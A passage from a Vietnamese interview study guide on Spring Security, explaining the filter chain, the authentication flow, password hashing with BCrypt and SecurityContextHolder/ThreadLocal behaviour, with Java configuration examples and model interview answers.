# 08.1. Spring Security, JWT & OAuth2

> Mức độ ưu tiên: ⭐⭐⭐ (rất hay hỏi) — Thời gian ôn đề xuất: 8–10 giờ

## Mục lục

- [Checklist kiến thức cần nắm](#checklist-kiến-thức-cần-nắm)
- [Phần 1: Kiến trúc Spring Security – chuỗi filter](#phần-1-kiến-trúc-spring-security--chuỗi-filter)
- [Phần 2: Authentication flow](#phần-2-authentication-flow)
- [Phần 3: SecurityContextHolder & ThreadLocal](#phần-3-securitycontextholder--threadlocal)
- [Phần 4: Cấu hình kiểu mới – Spring Security 6](#phần-4-cấu-hình-kiểu-mới--spring-security-6)
- [Phần 5: Authorization – URL & method security](#phần-5-authorization--url--method-security)
- [Phần 6: Session-based vs Stateless](#phần-6-session-based-vs-stateless)
- [Phần 7: JWT](#phần-7-jwt)
- [Phần 8: OAuth2 & OpenID Connect](#phần-8-oauth2--openid-connect)
- [Phần 9: CSRF & CORS](#phần-9-csrf--cors)
- [Phần 10: OWASP Top 10 & các lỗ hổng phổ biến](#phần-10-owasp-top-10--các-lỗ-hổng-phổ-biến)
- [Góc nhìn từ .NET](#góc-nhìn-từ-net)
- [Câu hỏi phỏng vấn thường gặp](#câu-hỏi-phỏng-vấn-thường-gặp)
- [Bẫy thường gặp & câu hỏi follow-up](#bẫy-thường-gặp--câu-hỏi-follow-up)
- [Bài tập thực hành](#bài-tập-thực-hành)
- [Tài liệu tham khảo](#tài-liệu-tham-khảo)

## Checklist kiến thức cần nắm

- [ ] Giải thích được đường đi của request qua `DelegatingFilterProxy`, `FilterChainProxy` và một hoặc nhiều `SecurityFilterChain`, và vì sao cần đủ ba lớp đó.
- [ ] Nói được thứ tự và vai trò của các filter chính: `SecurityContextHolderFilter`, `CsrfFilter`, `UsernamePasswordAuthenticationFilter`, `BearerTokenAuthenticationFilter`, `ExceptionTranslationFilter`, `AuthorizationFilter`.
- [ ] Mô tả được luồng xác thực qua `Authentication`, `AuthenticationManager`, `ProviderManager`, `AuthenticationProvider`, `UserDetailsService`.
- [ ] Giải thích được vì sao lưu mật khẩu bằng BCrypt chứ không phải SHA-256, và `DelegatingPasswordEncoder` với tiền tố `{bcrypt}` giúp nâng cấp thuật toán thế nào.
- [ ] Giải thích được `SecurityContextHolder` lưu dữ liệu trong `ThreadLocal`, các strategy của nó, và vì sao `@Async` mất thông tin user.
- [ ] Viết được cấu hình Spring Security 6: bean `SecurityFilterChain`, lambda DSL, `authorizeHttpRequests`, `requestMatchers`, và biết `WebSecurityConfigurerAdapter` đã bị xoá.
- [ ] Phân biệt được 401 và 403, và biết chúng được sinh ra ở `AuthenticationEntryPoint` và `AccessDeniedHandler`.
- [ ] Dùng được method security: `@EnableMethodSecurity`, `@PreAuthorize`, `@PostAuthorize`, SpEL, và biết hạn chế self-invocation.
- [ ] So sánh được xác thực dựa trên session với stateless token, và biết `SessionCreationPolicy.STATELESS` làm gì.
- [ ] Giải thích được cấu trúc JWT, các claim chuẩn, HS256 khác RS256/ES256 ra sao, và các lỗ hổng như `alg: none`, algorithm confusion, `kid`, JWKS.
- [ ] Thiết kế được cơ chế access token và refresh token, rotation, revoke, và biết nên lưu token ở đâu phía client.
- [ ] Giải thích được các vai trò trong OAuth2, flow Authorization Code + PKCE, Client Credentials, và vì sao Implicit và Password flow bị loại bỏ.
- [ ] Phân biệt được OAuth2 với OpenID Connect, ID token với access token, và biết UserInfo, discovery.
- [ ] Cấu hình được Spring Boot làm resource server với JWT (ví dụ với Keycloak).
- [ ] Giải thích được CSRF (khi nào cần, khi nào tắt được) và CORS (preflight, vì sao phải cấu hình trong Spring Security).
- [ ] Kể được OWASP Top 10 và cách phòng SQL injection, XSS, IDOR, SSRF, mass assignment trong ứng dụng Spring.

---

## Phần 1: Kiến trúc Spring Security – chuỗi filter

### 1.1. Bài toán: kiểm tra bảo mật ở đâu?

Hãy tưởng tượng bạn không có Spring Security. Mỗi controller phải tự đọc header `Authorization`, tự verify token, tự kiểm tra quyền:

```java
@GetMapping("/api/orders")
public List<OrderDto> list(HttpServletRequest req) {
    String token = req.getHeader("Authorization");          // lặp ở mọi endpoint
    if (token == null || !tokenService.isValid(token)) throw new UnauthorizedException();
    if (!tokenService.hasRole(token, "USER")) throw new ForbiddenException();
    return orderService.list();
}
```

Đây chính là vấn đề "cross-cutting concern" (xem `04-spring-core/02-aop-proxy-transaction.md`, Phần 1): logic bảo mật bị lặp ở hàng trăm chỗ, và chỉ cần quên ở một endpoint là có lỗ hổng.

Cách tốt hơn là kiểm tra **trước khi request tới controller**, ở một chỗ duy nhất. Trong thế giới Servlet, chỗ đó là **Filter**: một thành phần mà Servlet container (Tomcat) gọi trước khi request đến `DispatcherServlet` của Spring MVC. Spring Security về bản chất là **một chuỗi filter** được sắp xếp cẩn thận.

> 💡 **Hình dung đời thường**: chuỗi filter giống **các trạm kiểm soát ở sân bay**: kiểm tra vé, soi hành lý, kiểm tra hộ chiếu, kiểm tra cửa lên máy bay. Mỗi trạm làm một việc, theo thứ tự cố định. Hành khách chỉ tới được máy bay (controller) nếu qua hết các trạm. Trạm nào phát hiện vấn đề thì chặn lại ngay, không đi tiếp.

> 💡 **Liên hệ .NET**: đây là ý tưởng giống **middleware pipeline** của ASP.NET Core với `UseAuthentication()` và `UseAuthorization()`. Thứ tự quan trọng ở cả hai bên.

### 1.2. Bức tranh tổng thể

```
HTTP Request
    │
    ▼
┌──────────────────────── Servlet Container (Tomcat) ─────────────────────────┐
│  Filter 1 ─► ... ─► DelegatingFilterProxy("springSecurityFilterChain") ─► ...─► DispatcherServlet
│                              │
│                              ▼  (uỷ quyền cho bean trong ApplicationContext)
│                    ┌──────────────────────┐
│                    │   FilterChainProxy   │  ← bean Spring, điểm vào của Spring Security
│                    └──────────┬───────────┘
│                               │ chọn SecurityFilterChain ĐẦU TIÊN khớp request
│              ┌────────────────┴─────────────────┐
│              ▼                                  ▼
│   SecurityFilterChain #1 (/api/**)    SecurityFilterChain #2 (/**)
│     ├ DisableEncodeUrlFilter            ├ ...
│     ├ SecurityContextHolderFilter       ├ UsernamePasswordAuthenticationFilter
│     ├ HeaderWriterFilter                └ ...
│     ├ CorsFilter
│     ├ CsrfFilter
│     ├ LogoutFilter
│     ├ BearerTokenAuthenticationFilter
│     ├ RequestCacheAwareFilter
│     ├ SecurityContextHolderAwareRequestFilter
│     ├ AnonymousAuthenticationFilter
│     ├ ExceptionTranslationFilter
│     └ AuthorizationFilter
└──────────────────────────────────────────────────────────────────────────────┘
```

Đi theo một request `GET /api/orders`:

1. Tomcat chạy lần lượt các Servlet Filter đã đăng ký. Một trong số đó là **`DelegatingFilterProxy`** với tên `springSecurityFilterChain`.
2. `DelegatingFilterProxy` không tự làm gì cả, nó tìm bean Spring tên `springSecurityFilterChain` (chính là **`FilterChainProxy`**) và chuyển request cho bean đó.
3. `FilterChainProxy` xem danh sách các `SecurityFilterChain`, chọn chain **đầu tiên** khớp với URL. Ở đây `/api/orders` khớp chain #1.
4. Request chạy qua từng filter của chain #1: nạp SecurityContext, thêm security header, xử lý CORS, kiểm tra CSRF, đọc Bearer token, ... cuối cùng `AuthorizationFilter` quyết định có cho đi tiếp không.
5. Nếu qua hết, request quay lại chuỗi filter của Tomcat và tới `DispatcherServlet`, rồi tới controller.

### 1.3. Ba lớp cần phân biệt

Interviewer hay hỏi: "vì sao cần tới ba lớp, không gộp được sao?"

**`DelegatingFilterProxy`** là một Servlet `Filter` chuẩn, đăng ký trực tiếp với Tomcat. Lý do nó tồn tại: Tomcat khởi tạo các filter **theo vòng đời của nó**, có thể trước khi Spring ApplicationContext sẵn sàng. Vì vậy filter đăng ký với Tomcat không thể là bean Spring trực tiếp. `DelegatingFilterProxy` giải quyết bằng cách làm "cầu nối": nó chỉ giữ tên bean, và **tra bean một cách lười biếng** (lazy) khi request đầu tiên tới, lúc đó Spring đã sẵn sàng. Spring Boot tự đăng ký nó thông qua `DelegatingFilterProxyRegistrationBean`.

**`FilterChainProxy`** là một bean Spring, đóng vai trò điểm vào của Spring Security. Nó giữ danh sách `SecurityFilterChain` và chọn chain phù hợp. Nó cũng là nơi đặt các bước chung cho mọi request: **xoá `SecurityContext` sau khi request kết thúc** (để không rò rỉ danh tính sang request khác dùng lại thread), và áp dụng **`HttpFirewall`** để chặn URL độc hại (ví dụ chứa `../` hoặc ký tự mã hoá bất thường).

**`SecurityFilterChain`** là một cặp gồm `RequestMatcher` (chain này áp dụng cho URL nào) và danh sách filter. Nhờ có nhiều chain, bạn cấu hình được khác nhau cho từng nhóm URL: API stateless dùng JWT, còn trang web dùng form login và session.

| Thành phần | Là gì | Vì sao cần |
|---|---|---|
| `DelegatingFilterProxy` | Servlet `Filter` chuẩn, đăng ký với container | Container khởi tạo filter trước khi Spring context sẵn sàng, nên proxy này tra bean theo tên (`springSecurityFilterChain`) một cách lazy rồi uỷ quyền |
| `FilterChainProxy` | Bean Spring, một Filter đặc biệt | Chứa danh sách `SecurityFilterChain`, chọn chain khớp request; là nơi đặt các bước chung như clear `SecurityContext` sau request và `HttpFirewall` chặn URL độc hại |
| `SecurityFilterChain` | `RequestMatcher` cộng danh sách filter | Cho phép cấu hình khác nhau cho các nhóm URL (API stateless dùng JWT, web dùng form login) |

### 1.4. Vai trò các filter chính

Bạn không cần thuộc hết, nhưng nên nắm vai trò của những filter sau, theo đúng thứ tự trong chain:

- **`SecurityContextHolderFilter`** (Spring Security 6, thay cho `SecurityContextPersistenceFilter`): nạp `SecurityContext` (thông tin "ai đang đăng nhập") từ `SecurityContextRepository` (mặc định là HTTP session) vào `SecurityContextHolder`. Điểm khác với bản cũ: nó **không tự lưu lại** context sau request (Phần 3.3).
- **`HeaderWriterFilter`**: thêm các security header vào response: `X-Content-Type-Options`, `X-Frame-Options`, `Cache-Control`, `Strict-Transport-Security` (khi dùng HTTPS)...
- **`CorsFilter`**: xử lý CORS, đặc biệt là trả lời request preflight `OPTIONS` **trước khi** tới các filter xác thực (Phần 9.2).
- **`CsrfFilter`**: kiểm tra CSRF token với các request thay đổi trạng thái (POST, PUT, PATCH, DELETE) (Phần 9.1).
- **`LogoutFilter`**: xử lý `/logout`.
- **`UsernamePasswordAuthenticationFilter`**: dùng cho form login, đọc `username` và `password` từ request POST `/login`.
- **`BasicAuthenticationFilter`**: đọc header `Authorization: Basic ...`.
- **`BearerTokenAuthenticationFilter`**: đọc header `Authorization: Bearer ...`, dùng khi ứng dụng là OAuth2 resource server.
- **`AnonymousAuthenticationFilter`**: nếu tới đây vẫn chưa có ai đăng nhập, đặt một `AnonymousAuthenticationToken` để các bước sau luôn có một đối tượng `Authentication` (không bao giờ null).
- **`ExceptionTranslationFilter`**: bắt exception bảo mật từ các filter phía sau và biến nó thành response phù hợp (401 hoặc 403). Chi tiết ở Phần 4.3.
- **`AuthorizationFilter`** (Spring Security 6, thay cho `FilterSecurityInterceptor`): trạm cuối, kiểm tra quyền theo cấu hình `authorizeHttpRequests` thông qua `AuthorizationManager`.

Muốn xem chain thật đang chạy, đặt log level `org.springframework.security=DEBUG` hoặc `TRACE`. Spring sẽ in danh sách filter của mỗi chain lúc khởi động, và in từng filter mà mỗi request đi qua.

### 1.5. Nhiều SecurityFilterChain

Ứng dụng thường có hai phần: API cho mobile/SPA (stateless, JWT) và trang quản trị web (form login, session). Cấu hình cho hai phần này rất khác nhau, nên ta khai báo hai chain:

```java
@Configuration
@EnableWebSecurity
public class MultiChainConfig {

    @Bean
    @Order(1) // chain cụ thể hơn phải có order nhỏ hơn
    SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
        http.securityMatcher("/api/**") // chain này chỉ áp dụng cho /api/**
            .authorizeHttpRequests(auth -> auth.anyRequest().authenticated())
            .oauth2ResourceServer(oauth2 -> oauth2.jwt(Customizer.withDefaults()))
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .csrf(csrf -> csrf.disable()); // API stateless dùng Bearer token → không cần CSRF
        return http.build();
    }

    @Bean
    @Order(2)
    SecurityFilterChain webChain(HttpSecurity http) throws Exception {
        http.authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/css/**", "/login").permitAll()
                .anyRequest().authenticated())
            .formLogin(Customizer.withDefaults());
        return http.build();
    }
}
```

`FilterChainProxy` chọn chain **đầu tiên** khớp request, theo thứ tự `@Order`. Chain không có `securityMatcher` (như `webChain`) khớp **mọi** request, nên nó phải đứng **cuối cùng**. Nếu đặt nó `@Order(1)`, mọi request `/api/**` cũng sẽ đi vào chain web và chain API không bao giờ được dùng.

**Khi phỏng vấn, trả lời gọn như sau:** *"Spring Security là một chuỗi Servlet Filter. Tomcat gọi `DelegatingFilterProxy`, một filter chuẩn có nhiệm vụ tra bean Spring một cách lazy, vì container khởi tạo filter trước khi Spring context sẵn sàng. Nó uỷ quyền cho bean `FilterChainProxy`, bean này chọn `SecurityFilterChain` đầu tiên khớp URL và chạy các filter của chain: nạp SecurityContext, CORS, CSRF, các filter xác thực, anonymous, `ExceptionTranslationFilter`, cuối cùng là `AuthorizationFilter`. Request chỉ tới `DispatcherServlet` nếu qua hết. Có thể khai báo nhiều chain cho các nhóm URL khác nhau, chain chung nhất đặt cuối."*

---

## Phần 2: Authentication flow

### 2.1. Bài toán: kiểm tra username/password thế nào cho đúng?

Nghe thì đơn giản: tìm user theo username, so sánh mật khẩu. Nhưng một hệ thống thật cần nhiều hơn: hỗ trợ nhiều cách đăng nhập (form, Basic, JWT, LDAP, OAuth2), mỗi cách có logic riêng; kiểm tra tài khoản có bị khoá, hết hạn không; không để lộ cho kẻ tấn công biết username nào tồn tại; lưu mật khẩu an toàn. Spring Security tách những trách nhiệm này thành các thành phần nhỏ, mỗi cái làm một việc.

### 2.2. Các thành phần

Trước khi xem luồng, hãy làm quen với từng thành phần:

- **`Authentication`**: object đại diện cho một lần xác thực. Điều đặc biệt là nó vừa là **đầu vào** vừa là **đầu ra**. Trước khi xác thực, nó chứa thông tin người dùng gửi lên (username và password, gọi là `credentials`). Sau khi xác thực, nó chứa `principal` (thông tin user, thường là `UserDetails`), danh sách quyền (`authorities`), và `isAuthenticated() = true`.
- **`AuthenticationManager`**: interface chỉ có **một method duy nhất**: `Authentication authenticate(Authentication)`. Nhận vào token chưa xác thực, trả về token đã xác thực hoặc ném exception.
- **`ProviderManager`**: implementation phổ biến nhất của `AuthenticationManager`. Bản thân nó không xác thực, mà duyệt qua danh sách **`AuthenticationProvider`** và hỏi từng cái. Nó có thể có một `AuthenticationManager` cha để hỏi tiếp nếu không provider nào xử lý được. Mặc định nó **xoá credentials** (mật khẩu) khỏi object `Authentication` sau khi xác thực thành công (`eraseCredentialsAfterAuthentication`), để mật khẩu không nằm lâu trong bộ nhớ.
- **`AuthenticationProvider`**: thực sự xác thực **một loại token cụ thể**. Method `supports(Class)` cho biết nó xử lý loại nào. Ví dụ `DaoAuthenticationProvider` xử lý username/password, `JwtAuthenticationProvider` xử lý JWT.
- **`UserDetailsService`**: tải thông tin user theo username, trả về **`UserDetails`** gồm username, password đã hash, danh sách quyền, và các cờ enabled/locked/expired.
- **`PasswordEncoder`**: hash mật khẩu và so sánh mật khẩu người dùng nhập với hash đã lưu.
- **`GrantedAuthority`**: một quyền, biểu diễn bằng chuỗi như `ROLE_ADMIN`, `SCOPE_read`, `order:write`.

### 2.3. Luồng xác thực từng bước

```
  Filter (vd UsernamePasswordAuthenticationFilter)
      │ tạo Authentication chưa xác thực (UsernamePasswordAuthenticationToken(principal=username, credentials=password))
      ▼
  AuthenticationManager (interface)  ──impl──►  ProviderManager
                                                   │ duyệt danh sách AuthenticationProvider
                                                   │ provider nào supports(token.class) thì gọi authenticate()
                                                   ├──► DaoAuthenticationProvider
                                                   │        ├─► UserDetailsService.loadUserByUsername()
                                                   │        └─► PasswordEncoder.matches(raw, encoded)
                                                   ├──► JwtAuthenticationProvider (resource server)
                                                   └──► (không provider nào xử lý) → parent AuthenticationManager
      ▼
  Authentication đã xác thực (authenticated=true, principal=UserDetails, authorities=[ROLE_USER,...])
      │
      ▼
  SecurityContextHolder.getContext().setAuthentication(auth)
  + SecurityContextRepository.saveContext(...) (nếu dùng session)
  + AuthenticationSuccessHandler
```

Giải thích bằng lời, với ví dụ user `alice` đăng nhập bằng form:

1. `UsernamePasswordAuthenticationFilter` đọc `username=alice`, `password=secret123` từ request POST `/login`, và tạo một `UsernamePasswordAuthenticationToken` **chưa xác thực**.
2. Filter gọi `authenticationManager.authenticate(token)`. Đó là một `ProviderManager`.
3. `ProviderManager` duyệt các provider. `DaoAuthenticationProvider` trả lời `supports(UsernamePasswordAuthenticationToken.class) = true`, nên được gọi.
4. `DaoAuthenticationProvider` gọi `userDetailsService.loadUserByUsername("alice")`, nhận về `UserDetails` có password hash `{bcrypt}$2a$10$...`.
5. Nó gọi `passwordEncoder.matches("secret123", "{bcrypt}$2a$10$...")`. Kết quả đúng.
6. Nó kiểm tra các cờ trạng thái: tài khoản có bị khoá, bị vô hiệu, hết hạn không.
7. Nó tạo một `Authentication` **mới, đã xác thực**, với `principal` là `UserDetails` của alice và `authorities = [ROLE_USER]`.
8. Filter đặt object này vào `SecurityContextHolder`, lưu vào session nếu là ứng dụng stateful, rồi gọi `AuthenticationSuccessHandler` (ví dụ redirect về trang chủ).

Nếu bước 5 sai mật khẩu, provider ném `BadCredentialsException`, và filter gọi `AuthenticationFailureHandler`.

> 💡 **Hình dung đời thường**: `ProviderManager` giống **quầy lễ tân của toà nhà** có nhiều người kiểm tra chuyên biệt: một người kiểm tra thẻ nhân viên, một người kiểm tra giấy mời của khách, một người kiểm tra giấy phép nhà thầu. Lễ tân nhìn loại giấy tờ bạn đưa và chuyển cho đúng người. Không ai nhận thì chuyển lên lễ tân tổng (parent).

Bảng tóm tắt:

| Thành phần | Trách nhiệm |
|---|---|
| `Authentication` | Vừa là đầu vào (credentials) vừa là đầu ra (principal, authorities, `isAuthenticated()`) |
| `AuthenticationManager` | Interface với một method duy nhất: `Authentication authenticate(Authentication)` |
| `ProviderManager` | Implementation phổ biến, uỷ quyền cho chuỗi `AuthenticationProvider`, có thể có parent; mặc định xoá credentials sau khi xác thực thành công |
| `AuthenticationProvider` | Xác thực một loại token cụ thể, khai báo qua `supports()` |
| `UserDetailsService` | Tải user theo username, trả `UserDetails` (username, password hash, authorities, cờ enabled/locked/expired) |
| `PasswordEncoder` | Hash và so sánh mật khẩu |
| `GrantedAuthority` | Một quyền, dạng chuỗi như `ROLE_ADMIN`, `SCOPE_read`, `order:write` |

### 2.4. UserDetailsService tự viết

Trong thực tế, user nằm trong DB của bạn. Bạn implement `UserDetailsService` để Spring Security biết cách tải user:

```java
@Service
@RequiredArgsConstructor
public class DbUserDetailsService implements UserDetailsService {

    private final UserRepository userRepository;

    @Override
    @Transactional(readOnly = true)
    public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
        AppUser u = userRepository.findByUsername(username)
                .orElseThrow(() -> new UsernameNotFoundException("Không tìm thấy user")); // đừng lộ chi tiết ra client
        return User.withUsername(u.getUsername())
                .password(u.getPasswordHash())          // hash đã lưu, ví dụ "{bcrypt}$2a$10$..."
                .authorities(u.getRoles().stream()
                        .map(r -> new SimpleGrantedAuthority("ROLE_" + r.getName()))
                        .toList())
                .accountLocked(u.isLocked())
                .disabled(!u.isEnabled())
                .build();
    }
}
```

Method này chỉ **tải** user, không so sánh mật khẩu. Việc so sánh do `DaoAuthenticationProvider` làm bằng `PasswordEncoder`.

**Hai cơ chế bảo mật ngầm của `DaoAuthenticationProvider` mà bạn nên biết:**

1. **Che giấu username không tồn tại.** Mặc định (`hideUserNotFoundExceptions = true`), `UsernameNotFoundException` được đổi thành `BadCredentialsException`. Client luôn nhận cùng một thông báo "sai username hoặc mật khẩu", nên kẻ tấn công không dò được username nào tồn tại trong hệ thống.
2. **Chống timing attack.** Nếu user không tồn tại mà trả lời ngay, còn user tồn tại thì mất 100 ms để chạy BCrypt, kẻ tấn công đo thời gian phản hồi cũng biết được username nào tồn tại. Vì vậy khi user không tồn tại, provider vẫn chạy password encoder trên một hash giả để thời gian phản hồi tương đương.

### 2.5. PasswordEncoder & BCrypt

#### Bài toán: lưu mật khẩu thế nào?

Lưu mật khẩu dạng chữ thường là thảm hoạ: DB bị lộ là lộ hết. Hash bằng SHA-256 thì sao? Vẫn không đủ, vì hai lý do:
- **SHA-256 quá nhanh.** Nó được thiết kế để nhanh, và một GPU hiện đại thử được hàng tỷ hash SHA-256 mỗi giây. Mật khẩu 8 ký tự bị dò ra trong thời gian ngắn.
- **Không có salt thì bị rainbow table.** Cùng mật khẩu `123456` luôn cho cùng một hash, nên kẻ tấn công dùng bảng tra cứu tính sẵn (rainbow table) để đảo ngược hàng loạt.

**BCrypt** giải quyết cả hai: nó **chậm có chủ đích** (có tham số cost điều chỉnh được), và tự sinh **salt** (chuỗi ngẫu nhiên trộn vào mật khẩu trước khi hash) cho mỗi mật khẩu.

```java
@Bean
PasswordEncoder passwordEncoder() {
    // Mặc định encode bằng bcrypt, nhưng matches() hỗ trợ nhiều thuật toán theo tiền tố {id}
    return PasswordEncoderFactories.createDelegatingPasswordEncoder();
}
```

Các chi tiết cần nắm:

- **Định dạng hash**: `{bcrypt}$2a$10$<22 ký tự salt><31 ký tự hash>`. Số `10` là cost, nghĩa là 2^10 vòng lặp. `BCryptPasswordEncoder` mặc định strength 10.
- **Salt ngẫu nhiên được lưu chung trong chuỗi hash**, nên cùng một mật khẩu cho ra hash khác nhau mỗi lần, và bạn **không cần cột salt riêng**. Khi kiểm tra, BCrypt đọc salt từ chính chuỗi hash.
- **Chọn cost**: BCrypt chậm để chống brute force. Tài liệu Spring khuyên điều chỉnh cost sao cho việc hash mất khoảng 1 giây trên hệ thống của bạn, hoặc ít hơn tuỳ yêu cầu (đăng nhập quá chậm cũng ảnh hưởng trải nghiệm và tạo cơ hội tấn công từ chối dịch vụ).
- **BCrypt chỉ dùng 72 byte đầu** của mật khẩu; phần dư bị bỏ qua.
- **Lựa chọn mạnh hơn**: Argon2 (`Argon2PasswordEncoder`), SCrypt, PBKDF2. OWASP Password Storage Cheat Sheet hiện ưu tiên **Argon2id**.
- **Không bao giờ dùng**: MD5, SHA-1, SHA-256 không salt; mã hoá hai chiều (encrypt) mật khẩu (vì ai có khoá là giải mã được hết); `NoOpPasswordEncoder` ở production.

#### `DelegatingPasswordEncoder`: nâng cấp thuật toán dần dần

Giả sử hệ thống cũ lưu mật khẩu bằng SHA-256, giờ muốn chuyển sang BCrypt. Bạn không biết mật khẩu gốc của user nên không thể hash lại ngay. `DelegatingPasswordEncoder` giải quyết bằng **tiền tố `{id}`** đứng đầu mỗi hash:

1. Hash cũ được lưu dạng `{sha256}...`, hash mới dạng `{bcrypt}...`.
2. Khi kiểm tra, encoder đọc tiền tố và dùng đúng thuật toán tương ứng. Hash cũ vẫn kiểm tra được.
3. Khi tạo hash mới (đăng ký, đổi mật khẩu), nó luôn dùng thuật toán mặc định (bcrypt).
4. Kết hợp với `UserDetailsPasswordService`: khi user đăng nhập thành công bằng hash cũ, Spring tự **hash lại** mật khẩu bằng thuật toán mới và lưu xuống. Dần dần mọi user được nâng cấp mà không ai phải đặt lại mật khẩu.

### 2.6. Login API tự viết (JSON) với AuthenticationManager

Form login mặc định nhận dữ liệu dạng form. Với REST API, bạn thường muốn một endpoint `/api/auth/login` nhận JSON và trả về token:

```java
@Configuration
public class AuthBeans {
    @Bean
    AuthenticationManager authenticationManager(UserDetailsService uds, PasswordEncoder encoder) {
        DaoAuthenticationProvider provider = new DaoAuthenticationProvider(encoder); // constructor nhận encoder từ Security 6.3
        provider.setUserDetailsService(uds);
        return new ProviderManager(provider);
    }
}

@RestController
@RequiredArgsConstructor
@RequestMapping("/api/auth")
class AuthController {
    private final AuthenticationManager authenticationManager;
    private final TokenService tokenService;

    record LoginRequest(String username, String password) {}
    record TokenResponse(String accessToken, String refreshToken) {}

    @PostMapping("/login")
    TokenResponse login(@RequestBody LoginRequest req) {
        // Ném BadCredentialsException nếu sai → ExceptionTranslationFilter/handler trả 401
        Authentication auth = authenticationManager.authenticate(
                UsernamePasswordAuthenticationToken.unauthenticated(req.username(), req.password()));
        return new TokenResponse(tokenService.createAccessToken(auth), tokenService.createRefreshToken(auth));
    }
}
```

Controller không tự so sánh mật khẩu; nó tái sử dụng toàn bộ cơ chế ở 2.3 qua `AuthenticationManager`, nên được hưởng luôn các bảo vệ như che giấu username và chống timing attack. `TokenService` được trình bày ở Phần 7.3.

> ⚠️ Constructor `DaoAuthenticationProvider(PasswordEncoder)` có từ Spring Security 6.3. Với phiên bản cũ hơn, dùng `new DaoAuthenticationProvider()` rồi gọi `setPasswordEncoder(encoder)`.

**Khi phỏng vấn, trả lời gọn như sau:** *"Filter xác thực tạo một `Authentication` chưa xác thực rồi gọi `AuthenticationManager`, thường là `ProviderManager`. Nó duyệt các `AuthenticationProvider`, provider nào `supports` loại token đó thì xử lý; với username/password là `DaoAuthenticationProvider`, gọi `UserDetailsService` để tải user và `PasswordEncoder` để so mật khẩu, kiểm tra cờ khoá và hết hạn, rồi trả về `Authentication` đã xác thực kèm authorities. Kết quả được đặt vào `SecurityContextHolder`. Mật khẩu lưu bằng BCrypt hoặc Argon2 vì chậm có chủ đích và có salt; `DelegatingPasswordEncoder` với tiền tố `{id}` cho phép nâng cấp thuật toán dần."*

---

## Phần 3: SecurityContextHolder & ThreadLocal

### 3.1. Bài toán: code ở tầng service làm sao biết ai đang gọi?

Service tạo đơn hàng cần biết user hiện tại để ghi `created_by`. Truyền `username` qua tham số của mọi method từ controller xuống thì rất phiền. Spring Security cung cấp một chỗ "toàn cục" để lấy: **`SecurityContextHolder`**.

```
SecurityContextHolder ──(strategy)──► SecurityContext ──► Authentication ──► principal, authorities
```

```java
Authentication auth = SecurityContextHolder.getContext().getAuthentication();
String username = auth.getName();

// Trong controller, cách gọn hơn:
@GetMapping("/me")
public String me(@AuthenticationPrincipal Jwt jwt) { return jwt.getSubject(); }
```

Ở bất kỳ đâu trong cùng request, bạn đều lấy được `Authentication`. Trong controller, annotation `@AuthenticationPrincipal` inject thẳng principal (ở đây là object `Jwt`) vào tham số.

Nhưng "toàn cục" mà mỗi request lại thấy user khác nhau, vậy nó lưu ở đâu? Câu trả lời: trong **`ThreadLocal`**, tức một biến mà **mỗi thread có một bản riêng**. Trong mô hình Servlet truyền thống, mỗi request được xử lý trọn vẹn bởi một thread (thread-per-request), nên "của thread" cũng chính là "của request".

> 💡 **Hình dung đời thường**: `ThreadLocal` giống **tủ đồ cá nhân ở phòng gym**: mỗi người (thread) có một ngăn riêng. Cùng gọi "mở tủ của tôi" nhưng mỗi người mở ra ngăn của mình. Rắc rối xảy ra khi bạn nhờ người khác (thread khác) lấy đồ: họ mở tủ của **họ**, không phải của bạn.

### 3.2. Các strategy

`SecurityContextHolder` hỗ trợ ba cách lưu, gọi là strategy:

| Strategy | Hành vi |
|---|---|
| `MODE_THREADLOCAL` (mặc định) | Mỗi thread một context riêng; phù hợp mô hình thread-per-request của Servlet |
| `MODE_INHERITABLETHREADLOCAL` | Thread con **được tạo mới** sẽ kế thừa context của thread cha. Nguy hiểm với thread pool: thread được tái sử dụng có thể còn giữ context cũ của một request khác |
| `MODE_GLOBAL` | Một context cho cả JVM; chỉ hợp với ứng dụng desktop một người dùng |

Đặt strategy bằng `SecurityContextHolder.setStrategyName(...)` hoặc system property `spring.security.strategy`.

Vì sao `MODE_INHERITABLETHREADLOCAL` nguy hiểm với thread pool? Thread trong pool được tạo **một lần** rồi dùng lại. Nó kế thừa context của request đã khiến nó được tạo ra (giả sử là alice), và giữ nguyên context đó cho các tác vụ sau, kể cả tác vụ của bob. Kết quả: code chạy dưới danh tính alice khi bob gọi.

### 3.3. Các hệ quả quan trọng

**1. Phải clear context sau mỗi request.** Thread của Tomcat được dùng lại cho request khác. Nếu không xoá, request sau (của bob) có thể thấy `Authentication` của alice, tức **rò rỉ danh tính**. `FilterChainProxy` tự làm việc này trong khối `finally`. Nhưng nếu bạn tự tạo thread hoặc chạy code không đi qua filter, bạn phải tự clear.

**2. `@Async`, `CompletableFuture.supplyAsync`, executor đều chạy ở thread khác**, nên `SecurityContextHolder.getContext().getAuthentication()` trả về `null`. Cách giải là bọc executor để nó **copy context** từ thread gọi sang thread thực thi:

```java
@Bean
public Executor taskExecutor() {
    ThreadPoolTaskExecutor delegate = new ThreadPoolTaskExecutor();
    delegate.setCorePoolSize(8);
    delegate.initialize();
    // Bọc executor: copy SecurityContext của thread gọi sang thread thực thi, clear sau khi xong
    return new DelegatingSecurityContextAsyncTaskExecutor(delegate);
}
```

Khi bạn submit một tác vụ, `DelegatingSecurityContextAsyncTaskExecutor` chụp lại `SecurityContext` hiện tại, đặt nó vào thread thực thi trước khi chạy, và xoá đi sau khi chạy xong. Với các tác vụ lẻ, có thể dùng `DelegatingSecurityContextRunnable`. Một cách khác đơn giản và rõ ràng hơn: truyền thông tin user một cách tường minh qua tham số.

**3. WebFlux (reactive)** không dùng `ThreadLocal`, vì một request có thể nhảy qua nhiều thread. Thay vào đó, `ReactiveSecurityContextHolder` lưu context trong `Context` của Reactor, đi theo chuỗi reactive.

**4. Virtual threads (Java 21)**: `ThreadLocal` vẫn hoạt động bình thường (mỗi virtual thread có `ThreadLocal` riêng), nên mô hình thread-per-request giữ nguyên. Vẫn phải truyền context khi bạn tự tạo thread mới.

